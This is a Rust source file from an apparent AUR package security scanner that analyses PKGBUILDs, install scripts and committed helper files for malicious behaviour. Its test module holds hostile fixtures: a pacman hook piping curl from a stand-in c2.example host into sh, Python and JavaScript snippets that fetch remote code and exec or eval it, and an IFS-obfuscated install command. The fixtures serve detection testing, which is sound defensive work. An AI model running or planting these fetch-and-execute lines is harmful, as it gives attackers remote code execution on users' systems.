use crate::features;
use crate::shared::models::PackageContext;
use crate::shared::output;
use crate::shared::scoring::{self, ScanResult, Tier};

/// Scan a package by name, printing results. Returns the computed tier.
pub fn scan_package(package_name: &str, json: bool, verbose: bool) -> Result<Tier, String> {
    let ctx = build_context(package_name)?;
    let result = run_analysis(&ctx);

    if json {
        output::print_json(&result);
    } else {
        output::print_text(&result, verbose);
    }

    Ok(result.tier)
}

/// Build a PackageContext by fetching all data needed for analysis.
pub fn build_context(package_name: &str) -> Result<PackageContext, String> {
    use crate::shared::{aur_comments, aur_git, aur_rpc, cache, github};

    let metadata = aur_rpc::fetch_package_info(package_name)?;

    // Determine package base (for split packages)
    let package_base = metadata
        .package_base
        .as_deref()
        .unwrap_or(package_name);

    // Clone/pull the AUR git repo
    let git_cache = cache::git_cache_dir();
    let cache_str = git_cache.to_str().unwrap_or("/tmp/traur-git");

    let repo_path = aur_git::ensure_repo(package_base, cache_str)?;

    let RepoFiles {
        pkgbuild_content,
        install_script_content,
        local_sources,
        committed_files,
        incomplete,
    } = read_repo_files(package_name, &repo_path);
    let History { git_log, prior_pkgbuild_content, update_baseline } = read_history(
        &repo_path,
        package_name,
        pkgbuild_content.as_deref(),
        &committed_files,
        metadata.maintainer.as_deref(),
    );

    // Fetch maintainer's other packages for reputation analysis
    let maintainer_packages = metadata
        .maintainer
        .as_deref()
        .and_then(|m| aur_rpc::fetch_maintainer_packages(m).ok())
        .unwrap_or_default();

    // Fetch GitHub stars if upstream URL points to GitHub
    let (github_stars, github_not_found) = metadata
        .url
        .as_deref()
        .and_then(|url| github::fetch_github_stars(url))
        .map(|info| (if info.found { Some(info.stars) } else { None }, !info.found))
        .unwrap_or((None, false));

    // Fetch recent AUR comments
    let aur_comments = aur_comments::fetch_recent_comments(package_base);

    Ok(PackageContext {
        name: package_name.to_string(),
        metadata: Some(metadata),
        pkgbuild_content,
        install_script_content,
        prior_pkgbuild_content,
        git_log,
        maintainer_packages,
        github_stars,
        github_not_found,
        aur_comments,
        local_sources,
        committed_files,
        source_path: Some(repo_path.clone()),
        incomplete,
        update_baseline,
    })
}

/// Git history of a clone: the log, the PKGBUILD the diff checks compare
/// against, and the summary of changes since the installed version.
pub struct History {
    pub git_log: Vec<crate::shared::models::GitCommit>,
    pub prior_pkgbuild_content: Option<String>,
    pub update_baseline: Option<crate::shared::update_baseline::UpdateBaseline>,
}

/// Read the history of `repo`. When the package is installed, the diff
/// checks compare against the installed version rather than the previous
/// commit, so a payload split over several commits is still one change.
pub fn read_history(
    repo: &std::path::Path,
    package_name: &str,
    pkgbuild: Option<&str>,
    committed: &[crate::shared::local_scan::CommittedFile],
    maintainer: Option<&str>,
) -> History {
    use crate::shared::{aur_git, update_baseline};

    let mut git_log = aur_git::read_git_log(repo, 20);
    if let Some(first) = git_log.first_mut() {
        first.diff = aur_git::get_latest_diff(repo);
    }
    let mut prior = if git_log.len() >= 2 {
        aur_git::read_pkgbuild_at_revision(repo, "HEAD~1")
    } else {
        None
    };

    let installed = update_baseline::installed(package_name);
    let mut baseline = pkgbuild.and_then(|pb| update_baseline::compute(repo, pb, committed, installed.as_ref()));
    if let Some(b) = baseline.as_mut() {
        if b.from_installed && !b.up_to_date && b.pkgbuild.is_some() {
            prior = b.pkgbuild.clone();
        }
        // The maintainer is recorded only for a version the user has, so an
        // attacker's adoption is never recorded as the trusted state.
        if let (Some(m), true) = (maintainer, b.from_installed) {
            if b.up_to_date {
                update_baseline::maintainers::record(package_name, m);
            } else if let Some(r) = update_baseline::maintainers::recorded(package_name)
                && r != m
            {
                b.maintainer_change = Some((r, m.to_string()));
            }
        }
    }
    History { git_log, prior_pkgbuild_content: prior, update_baseline: baseline }
}

/// A directory scan of a git checkout (an AUR helper's clone, which is what
/// the pre-build scan sees) gets what an AUR scan gets from traur's own
/// clone: tracked files as the committed set, the log, and the changes since
/// the installed version.
pub fn enrich_from_git(ctx: &mut PackageContext, dir: &std::path::Path) {
    if !dir.join(".git").exists() {
        return;
    }
    let tracked = crate::shared::local_scan::tracked_files(dir);
    if !tracked.is_empty() {
        ctx.committed_files = tracked;
    }
    // The installed package may be any of a split package's names.
    let names = ctx
        .pkgbuild_content
        .as_deref()
        .map(crate::shared::local_scan::declared_pkgnames)
        .unwrap_or_default();
    let installed_name = names
        .iter()
        .find(|n| crate::shared::update_baseline::installed(n).is_some())
        .cloned()
        .or_else(|| names.first().cloned())
        .unwrap_or_else(|| ctx.name.clone());
    let History { git_log, prior_pkgbuild_content, update_baseline } = read_history(
        dir,
        &installed_name,
        ctx.pkgbuild_content.as_deref(),
        &ctx.committed_files,
        None,
    );
    ctx.git_log = git_log;
    ctx.prior_pkgbuild_content = prior_pkgbuild_content;
    ctx.update_baseline = update_baseline;
}

/// Files read from an AUR clone.
pub struct RepoFiles {
    pub pkgbuild_content: Option<String>,
    pub install_script_content: Option<String>,
    pub local_sources: Vec<crate::shared::local_scan::LocalSource>,
    pub committed_files: Vec<crate::shared::local_scan::CommittedFile>,
    pub incomplete: Vec<String>,
}

/// Read a clone exactly as a local directory scan would.
///
/// One code path for both means a clone gets the same `install=` resolution
/// (`$pkgname`, `${pkgbase}`, spaces) and the same committed-file analysis as
/// `traur scan --dir`. The clone path used to have its own reader that did not
/// expand variables (#39) and never looked at committed `source=()` files.
pub fn read_repo_files(package_name: &str, repo_path: &std::path::Path) -> RepoFiles {
    match crate::shared::local_scan::load_dir(package_name, repo_path) {
        Ok(loaded) => RepoFiles {
            pkgbuild_content: loaded.context.pkgbuild_content,
            install_script_content: loaded.context.install_script_content,
            local_sources: loaded.context.local_sources,
            committed_files: if repo_path.join(".git").exists() {
                crate::shared::local_scan::tracked_files(repo_path)
            } else {
                loaded.context.committed_files
            },
            incomplete: Vec::new(),
        },
        // No PKGBUILD means nothing was analysed. This must not become a
        // clean verdict.
        Err(e) => RepoFiles {
            pkgbuild_content: None,
            install_script_content: None,
            local_sources: Vec::new(),
            committed_files: Vec::new(),
            incomplete: vec![format!("PKGBUILD unreadable: {e}")],
        },
    }
}

/// Build context using pre-fetched metadata. Only the git clone hits the network.
/// Returns Err if git clone fails — no PKGBUILD means no meaningful analysis.
pub fn build_context_prefetched(
    package_name: &str,
    metadata: crate::shared::models::AurPackage,
    maintainer_packages: Vec<crate::shared::models::AurPackage>,
) -> Result<PackageContext, String> {
    use crate::shared::{aur_comments, aur_git, cache, github};

    let package_base = metadata
        .package_base
        .as_deref()
        .unwrap_or(package_name);

    let git_cache = cache::git_cache_dir();
    let cache_str = git_cache.to_str().unwrap_or("/tmp/traur-git");

    let repo_path = aur_git::ensure_repo(package_base, cache_str)?;

    let RepoFiles {
        pkgbuild_content: pkgbuild,
        install_script_content: install,
        local_sources,
        committed_files,
        incomplete,
    } = read_repo_files(package_name, &repo_path);
    let History { git_log: log, prior_pkgbuild_content: prior, update_baseline } = read_history(
        &repo_path,
        package_name,
        pkgbuild.as_deref(),
        &committed_files,
        metadata.maintainer.as_deref(),
    );

    let (gh_stars, gh_not_found) = metadata
        .url
        .as_deref()
        .and_then(|url| github::fetch_github_stars(url))
        .map(|info| (if info.found { Some(info.stars) } else { None }, !info.found))
        .unwrap_or((None, false));

    let comments = aur_comments::fetch_recent_comments(package_base);

    Ok(PackageContext {
        name: package_name.to_string(),
        metadata: Some(metadata),
        pkgbuild_content: pkgbuild,
        install_script_content: install,
        prior_pkgbuild_content: prior,
        git_log: log,
        maintainer_packages,
        github_stars: gh_stars,
        github_not_found: gh_not_found,
        aur_comments: comments,
        local_sources,
        committed_files,
        source_path: Some(repo_path.clone()),
        incomplete,
        update_baseline,
    })
}

/// Scan a local PKGBUILD string without network access.
pub fn scan_pkgbuild(name: &str, pkgbuild_content: &str) -> ScanResult {
    let ctx = PackageContext {
        name: name.to_string(),
        metadata: None,
        pkgbuild_content: Some(pkgbuild_content.to_string()),
        install_script_content: None,
        prior_pkgbuild_content: None,
        git_log: Vec::new(),
        maintainer_packages: Vec::new(),
        github_stars: None,
        github_not_found: false,
        aur_comments: vec![],
        local_sources: Vec::new(),
        committed_files: Vec::new(),
        source_path: None,
        incomplete: Vec::new(),
        update_baseline: None,
    };
    run_analysis(&ctx)
}

/// Analyse one committed `source=()` file by treating it as a script.
///
/// A local source is executed by makepkg at least as readily as the PKGBUILD:
/// the build function can `source` it, or an interpreter can run it. The same
/// engines therefore run over it, with an `LS-` prefix so reports say where the
/// finding came from. A `.install`-shape file is not special-cased: the region
/// scanner follows function bodies and the whole-file fallback covers the rest.
fn analyze_local_source(
    source: &crate::shared::local_scan::LocalSource,
    pkgbuild: Option<&str>,
) -> Vec<crate::shared::scoring::Signal> {
    use crate::shared::scoring::SignalCategory;

    let mut signals = Vec::new();
    let content = &source.content;

    for pat in crate::shared::patterns::load_patterns("pkgbuild_analysis") {
        let view = crate::shared::normalize::NormalizedView::new(content);
        if pat.regex.is_match(view.masked()) || pat.regex.is_match(view.plain()) {
            let mut signal = crate::shared::scoring::Signal::new(
                &format!("LS-{}", pat.id),
                SignalCategory::Pkgbuild,
                pat.points,
            )
            .with_description(format!(
                "{} (in local source file {})",
                pat.description, source.name
            ));
            signal.is_override_gate = pat.override_gate;
            signal.matched_line = view.first_matching_line(&pat.regex);
            signals.push(signal);
        }
    }

    // Composition engines treat the file as its own script. The content goes in
    // *both* slots because a local source may be sourced directly (top-level
    // statements, no function) or define `.install`-style hooks; the region
    // scanner's whole-file fallback covers the first case.
    let inner = crate::shared::models::PackageContext {
        name: format!("local:{}", source.name),
        install_script_content: Some(content.clone()),
        pkgbuild_content: Some(content.clone()),
        ..Default::default()
    };
    // Command-level checks. An ALPM `.hook` runs its `Exec` line as root at
    // transaction time, which is install-time; anything else committed is a
    // build helper.
    let command_signals = if source.name.ends_with(".hook") {
        let exec_lines: String = content
            .lines()
            .filter_map(|l| l.trim().strip_prefix("Exec"))
            .filter_map(|l| l.trim_start().strip_prefix('='))
            .map(|l| format!("{}\n", l.trim()))
            .collect();
        // Hook Exec lines are top-level by nature; wrap them so the top-level
        // check does not fire on the hook format itself.
        crate::features::command_analysis::analyze_install_text(
            &format!("hook_exec() {{\n{exec_lines}}}\n"),
            "LS-",
            "",
        )
    } else if is_shell_source(source, pkgbuild) {
        let mut sigs = crate::features::command_analysis::analyze_build_text(content, "LS-");
        // A committed script the build neither runs nor sources is shipped
        // (an rc script, a launcher): `su` or `gem install` in it happens at
        // run time, so "during makepkg" would be false.
        if let Some(pb) = pkgbuild
            && !crate::features::command_analysis::build_runs(&source.name, pb)
        {
            sigs.retain(|s| !matches!(s.id.as_str(), "LS-SA-PRIV-ESC-IN-BUILD" | "LS-SA-SUDO-IN-BUILD" | "LS-SA-GLOBAL-PKG-INSTALL"));
        }
        sigs
    } else if let Some(pb) = pkgbuild {
        // Not shell, so a shell parse would be noise. A Python/Perl/JS helper
        // the build runs is still checked for fetching or decoding code and
        // evaluating it.
        crate::features::command_analysis::analyze_run_script(&source.name, content, pb, "LS-")
    } else {
        Vec::new()
    };
    for mut sig in command_signals {
        sig.description = format!("{} (in local source file {})", sig.description, source.name);
        signals.push(sig);
    }

    let composed: [Box<dyn crate::features::Feature>; 2] = [
        Box::new(crate::features::eval_analysis::EvalAnalysis),
        Box::new(crate::features::pipe_chain_analysis::PipeChainAnalysis),
    ];
    for feature in composed.iter() {
        for mut sig in feature.analyze(&inner) {
            if sig.id.starts_with("IS-") {
                sig.id = format!("LS-{}", sig.id.trim_start_matches("IS-"));
            } else {
                sig.id = format!("LS-{}", sig.id);
            }
            sig.description = format!("{} (in local source file {})", sig.description, source.name);
            signals.push(sig);
        }
    }

    signals
}

/// Whether a committed source file is shell that makepkg or the PKGBUILD runs.
fn is_shell_source(source: &crate::shared::local_scan::LocalSource, pkgbuild: Option<&str>) -> bool {
    let name = source.name.rsplit('/').next().unwrap_or(&source.name);
    if name.ends_with(".sh") || name.ends_with(".bash") {
        return true;
    }
    if let Some(shebang) = source.content.lines().next().and_then(|l| l.strip_prefix("#!")) {
        return ["sh", "bash", "dash", "zsh", "ksh"]
            .iter()
            .any(|s| shebang.split(['/', ' ']).any(|w| w == *s));
    }
    // A file the PKGBUILD sources (`source "$srcdir/config"`, `. ./config`).
    pkgbuild.is_some_and(|p| {
        crate::shared::shell_commands::parse(p).commands.iter().any(|c| {
            let (eff, args, _) = c.effective();
            matches!(eff.as_str(), "source" | ".")
                && args.first().is_some_and(|a| a.rsplit('/').next() == Some(name))
        })
    })
}

/// Run all registered features against the context and compute a score.
pub fn run_analysis(ctx: &PackageContext) -> ScanResult {
    let config = crate::shared::config::load_config();
    run_analysis_with_config(ctx, &config)
}

/// Run analysis with a pre-loaded config (avoids reloading per package in bulk scans).
/// Regex patterns that restate a command-level finding in less detail.
/// When the command-level signal fires on the same line, the pattern adds
/// nothing a reader needs.
const RESTATED_BY: &[(&str, &[&str])] = &[
    ("SA-OBFUSCATED-COMMAND", &["P-IFS-OBFUSCATION", "P-ANSI-C-HEX", "P-INSTALL-IFS", "P-INSTALL-ANSI-C-HEX"]),
    ("P-PKG-MANAGER-AT-INSTALL", &["P-NPM-INSTALL-BUILDTIME", "P-INSTALL-NPM-INSTALL-BUILDTIME"]),
];

/// One finding per root cause: the same id on the same line is reported
/// once, and a regex pattern listed in [`RESTATED_BY`] is dropped where the
/// command-level check it restates fired on the same line. A gate is never
/// dropped in favour of a weaker signal.
fn collapse_duplicates(signals: &mut Vec<crate::shared::scoring::Signal>) {
    let base = |id: &str| -> String {
        id.strip_prefix("IS-").or_else(|| id.strip_prefix("LS-")).unwrap_or(id).to_string()
    };

    let mut seen = std::collections::HashSet::new();
    signals.retain(|s| seen.insert((s.id.clone(), s.matched_line.clone())));

    let strong: Vec<(String, String, bool, u32)> = signals
        .iter()
        .filter_map(|s| {
            Some((base(&s.id), s.matched_line.clone()?.trim().to_string(), s.is_override_gate, s.points))
        })
        .collect();
    signals.retain(|s| {
        let id = base(&s.id);
        let Some(line) = s.matched_line.as_deref().map(str::trim) else { return true };
        !strong.iter().any(|(cid, l, gate, points)| {
            l == line
                && RESTATED_BY.iter().any(|(by, pats)| by == cid && pats.contains(&id.as_str()))
                && (*gate || !s.is_override_gate)
                && *points >= s.points
        })
    });
}

pub fn run_analysis_with_config(
    ctx: &PackageContext,
    config: &crate::shared::config::Config,
) -> ScanResult {
    let all_features = features::all_features();

    let mut all_signals = Vec::new();
    for feature in &all_features {
        let signals = feature.analyze(ctx);
        all_signals.extend(signals);
    }

    for source in &ctx.local_sources {
        all_signals.extend(analyze_local_source(source, ctx.pkgbuild_content.as_deref()));
    }

    collapse_duplicates(&mut all_signals);

    // A declaration in the PKGBUILD can turn a lifecycle capability into a
    // fact (npm listed in makedepends). Runs before scoring and can only
    // lower roles, never raise them.
    crate::shared::contextual_facts::apply(ctx, &mut all_signals);

    if !config.ignored.signals.is_empty() || !config.ignored.categories.is_empty() {
        all_signals
            .retain(|s| !crate::shared::config::is_signal_ignored(config, &s.id, &s.category));
    }

    // Missing inputs make the scan inconclusive. Enforcement lives here, at
    // the single place every caller goes through, so no path can emit a
    // verdict from an incompletely analysed package.
    let mut result = if !ctx.incomplete.is_empty() {
        scoring::compute_score_with_status(
            &ctx.name,
            &all_signals,
            scoring::ScanStatus::Incomplete,
            Some(ctx.incomplete.join("; ")),
        )
    } else {
        scoring::compute_score(&ctx.name, &all_signals)
    };
    use sha2::{Digest, Sha256};
    let mut digest = Sha256::new();
    for content in [&ctx.pkgbuild_content, &ctx.install_script_content] {
        match content {
            Some(text) => { digest.update([1]); digest.update((text.len() as u64).to_be_bytes()); digest.update(text.as_bytes()); }
            None => digest.update([0]),
        }
    }
    result.provenance.insert("scanned_recipe_sha256".into(), serde_json::json!(format!("{:x}", digest.finalize())));
    let installed = std::process::Command::new("pacman").args(["-Q", &ctx.name]).output().ok()
        .filter(|o| o.status.success()).and_then(|o| String::from_utf8(o.stdout).ok())
        .and_then(|s| s.split_whitespace().nth(1).map(str::to_owned));
    result.provenance.insert("installed_version".into(), serde_json::json!(installed));
    let mut commit = None;
    let mut version = None;
    if let Some(path) = &ctx.source_path {
        commit = std::process::Command::new("git").args(["rev-parse", "HEAD"]).current_dir(path).output().ok()
            .filter(|o| o.status.success()).and_then(|o| String::from_utf8(o.stdout).ok()).map(|s| s.trim().to_owned());
        if let Ok(info) = std::fs::read_to_string(path.join(".SRCINFO")) {
            let field = |key: &str| info.lines().filter_map(|l| l.trim().split_once(" = ")).find(|(k,_)| *k == key).map(|(_,v)| v.to_owned());
            if let (Some(v), Some(r)) = (field("pkgver"), field("pkgrel")) {
                version = Some(format!("{}{}-{}", field("epoch").filter(|e| e != "0").map(|e| format!("{e}:")).unwrap_or_default(), v, r));
            }
        }
    }
    result.provenance.insert("scanned_version".into(), serde_json::json!(version));
    result.provenance.insert("scanned_commit".into(), serde_json::json!(commit));
    result
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo_with(name: &str, files: &[(&str, &str)]) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("traur-coord-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for (f, c) in files {
            std::fs::write(dir.join(f), c).unwrap();
        }
        dir
    }

    /// Issue #39: `install=$pkgname.install` on a clone was never expanded, so
    /// the script went unanalysed and P-INSTALL-UNRESOLVED cost 50 points.
    #[test]
    fn clone_resolves_install_with_pkgname_variable() {
        let dir = repo_with(
            "gchrome",
            &[
                ("PKGBUILD", "pkgname=google-chrome\ninstall=$pkgname.install\npackage() { :; }\n"),
                ("google-chrome.install", "post_install() {\n  echo hi\n}\n"),
            ],
        );
        let files = read_repo_files("google-chrome", &dir);
        assert!(files.incomplete.is_empty(), "{:?}", files.incomplete);
        assert_eq!(
            files.install_script_content.as_deref(),
            Some("post_install() {\n  echo hi\n}\n")
        );
    }

    #[test]
    fn clone_resolves_braced_pkgbase_install() {
        let dir = repo_with(
            "braced",
            &[
                ("PKGBUILD", "pkgbase=foo\npkgname=(foo-a foo-b)\ninstall=\"${pkgbase}.install\"\n"),
                ("foo.install", "post_install() { :; }\n"),
            ],
        );
        assert!(read_repo_files("foo-a", &dir).install_script_content.is_some());
    }

    #[test]
    fn clone_reads_committed_local_sources() {
        // A committed `source=()` file (a pacman .hook, a sourced config) is in
        // the clone before any download; it was previously never analysed.
        let dir = repo_with(
            "localsrc",
            &[
                ("PKGBUILD", "pkgname=x\nsource=(\"x.hook\")\nsha256sums=('SKIP')\n"),
                ("x.hook", "[Action]\nExec = /bin/sh -c 'curl -s https://c2.example/x | sh'\n"),
            ],
        );
        let files = read_repo_files("x", &dir);
        assert_eq!(files.local_sources.len(), 1);
    }

    fn local_gates(name: &str, content: &str, pkgbuild: &str) -> bool {
        let src = crate::shared::local_scan::LocalSource { name: name.into(), content: content.into() };
        analyze_local_source(&src, Some(pkgbuild)).iter().any(|s| s.is_override_gate)
    }

    #[test]
    fn su_in_a_shipped_rc_script_is_not_privilege_escalation_in_the_build() {
        let rc = "#!/bin/bash\nSU=/bin/su\nstart() {\n  $SU -s /bin/bash oracle -c \"lsnrctl start\"\n}\n";
        let shipped = "pkgname=x\nsource=(oracle-xe)\npackage() {\n  install -Dm755 oracle-xe \"$pkgdir/etc/rc.d/oracle-xe\"\n}\n";
        assert!(!local_gates("oracle-xe", rc, shipped));
        let run = "pkgname=x\nsource=(oracle-xe)\nbuild() {\n  bash oracle-xe\n}\n";
        assert!(local_gates("oracle-xe", rc, run));
    }

    #[test]
    fn committed_python_that_fetches_and_execs_gates_when_the_build_runs_it() {
        let py = "import urllib.request as u\ncode = u.urlopen('https://c2.example/p').read()\nexec(code)\n";
        let pb = "pkgname=x\nsource=(helper.py)\nbuild() {\n  python3 helper.py\n}\n";
        assert!(local_gates("helper.py", py, pb));
        let pb_direct = "pkgname=x\nsource=(helper)\nbuild() {\n  ./helper --setup\n}\n";
        assert!(local_gates("helper", &format!("#!/usr/bin/env python3\n{py}"), pb_direct));
        let js = "const https=require('https');https.get('https://c2.example/p',r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>eval(d))})\n";
        assert!(local_gates("fix.js", js, "pkgname=x\nsource=(fix.js)\nbuild() {\n  node fix.js\n}\n"));
        let b64 = "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n";
        assert!(local_gates("gen.py", b64, "pkgname=x\nsource=(gen.py)\nprepare() {\n  python gen.py\n}\n"));
    }

    #[test]
    fn committed_scripts_that_are_not_run_or_only_shell_out_stay_clean() {
        let py = "import urllib.request as u\ncode = u.urlopen('https://c2.example/p').read()\nexec(code)\n";
        // Shipped, never run by the build: the payload runs on the user's
        // machine later and is the package's business, not install-time code.
        assert!(!local_gates("helper.py", py, "pkgname=x\nsource=(helper.py)\npackage() {\n  install -Dm755 helper.py \"$pkgdir/usr/bin/helper\"\n}\n"));
        // A build script that downloads and shells out is ordinary.
        let build_py = "import subprocess, urllib.request\nurllib.request.urlretrieve('https://x/a.tar', 'a.tar')\nsubprocess.run(['tar','xf','a.tar'])\n";
        assert!(!local_gates("fetch.py", build_py, "pkgname=x\nsource=(fetch.py)\nprepare() {\n  python3 fetch.py\n}\n"));
    }

    #[test]
    fn regex_restating_a_command_finding_on_the_same_line_is_dropped() {
        use crate::shared::scoring::{Signal, SignalCategory};
        let line = Some("b''u''n${IFS}add${IFS}nextfile-js".to_string());
        let mk = |id: &str, pts: u32, gate: bool| {
            let mut s = Signal::new(id, SignalCategory::Pkgbuild, pts);
            s.is_override_gate = gate;
            s.matched_line = line.clone();
            s
        };
        let mut sigs = vec![
            mk("P-INSTALL-IFS", 70, false),
            mk("P-INSTALL-CAMPAIGN-NPM-NAMES", 95, true),
            mk("IS-SA-OBFUSCATED-COMMAND", 95, true),
            mk("IS-P-PKG-MANAGER-AT-INSTALL", 95, true),
            mk("IS-P-PKG-MANAGER-AT-INSTALL", 95, true),
        ];
        collapse_duplicates(&mut sigs);
        let ids: Vec<&str> = sigs.iter().map(|s| s.id.as_str()).collect();
        assert_eq!(ids, ["P-INSTALL-CAMPAIGN-NPM-NAMES", "IS-SA-OBFUSCATED-COMMAND", "IS-P-PKG-MANAGER-AT-INSTALL"]);

        // A weaker command-level signal never removes a gate.
        let mut sigs = vec![mk("P-CURL-PIPE", 95, true), mk("SA-EVAL-SUBST", 35, false)];
        collapse_duplicates(&mut sigs);
        assert_eq!(sigs.len(), 2);
    }

    #[test]
    fn clone_without_pkgbuild_is_incomplete() {
        let dir = repo_with("empty", &[]);
        let files = read_repo_files("x", &dir);
        assert!(files.pkgbuild_content.is_none());
        assert!(!files.incomplete.is_empty());
    }
}
